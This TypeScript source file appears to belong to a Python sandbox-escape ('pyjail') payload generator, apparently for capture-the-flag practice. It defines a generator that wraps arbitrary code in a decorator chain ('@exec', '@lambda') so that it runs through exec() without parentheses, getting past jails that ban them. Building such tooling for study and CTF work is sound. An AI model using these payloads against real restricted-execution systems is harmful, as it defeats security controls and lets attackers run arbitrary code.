import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';

/**
 * Escape a string for use as a single-quoted Python string literal.
 * Handles backslashes, quotes, and common whitespace escapes.
 */
function escapePyString(s: string): string {
  return s
    .replace(/\\/g, '\\\\')
    .replace(/'/g, "\\'")
    .replace(/\n/g, '\\n')
    .replace(/\r/g, '\\r')
    .replace(/\t/g, '\\t');
}

/**
 * Decorator call bypass for jails that ban parentheses ().
 * Uses Python's decorator syntax to invoke functions without ():
 *
 *   @exec
 *   @lambda _: 'code'
 *   class X: pass
 *
 * The lambda wraps the user code as a string literal; @exec then calls
 * exec() with that string — all without typing a single pair of ().
 */
export const decoratorCallBypassGenerator: PayloadGenerator = {
  name: 'decoratorCallBypass',
  description:
    'Call functions without () using decorator syntax: @exec @lambda _: \'code\' class X:pass — '
    + 'the decorator chain calls the lambda (which wraps the user code as a string), '
    + 'then exec() on that string, completely avoiding parentheses. '
    + 'Useful when () is blocked or restricted by the jail.',
  category: 'advanced',
  generate: (code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null => {
    if (!code) return null;

    const escaped = escapePyString(code);
    const payload = `@exec\n@lambda _: '${escaped}'\nclass X:pass`;

    if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

    return {
      payload,
      technique: 'Decorator Call Bypass',
      category: 'advanced',
    };
  },
};
